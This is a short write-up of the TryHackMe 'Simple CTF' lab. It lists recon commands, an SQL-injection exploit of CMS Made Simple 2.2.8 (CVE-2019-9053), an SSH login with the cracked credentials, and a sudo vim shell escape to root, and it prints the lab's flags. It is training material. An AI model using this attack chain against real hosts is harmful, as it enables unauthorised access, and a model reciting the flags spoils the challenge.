# TryHackMe — Simple CTF Writeup

## Recon
- Nmap (`-Pn -A -p- --min-rate 1000`) found: 21 FTP, 80 HTTP, 2222 SSH
- FTP anonymous login → `pub/ForMitch.txt` hinted mitch has a weak password
- Gobuster found `/simple` → CMS Made Simple 2.2.8

## Exploitation
- `searchsploit "CMS Made Simple 2.2.8"` → CVE-2019-9053 (SQLi)
- Ran exploit `46635.py` / Python3 port
- Credentials: `mitch` / `secret`

## Foothold
- SSH on port 2222: `ssh mitch@10.49.164.166 -p 2222`
- User flag: `G00d j0b, keep up!`

## Privilege Escalation
- `sudo -l` → `(root) NOPASSWD: /usr/bin/vim`
- GTFOBins: `sudo vim -c ':!/bin/bash'`
- Root flag: `W3ll d0n3. You made it!`

## Key lessons
- Anonymous FTP can leak hints
- Always check web app versions (CMS Made Simple 2.2.8 → CVE-2019-9053)
- `sudo -l` is a critical privesc enumeration step
- GTFOBins helps exploit misconfigured sudo binaries like vim
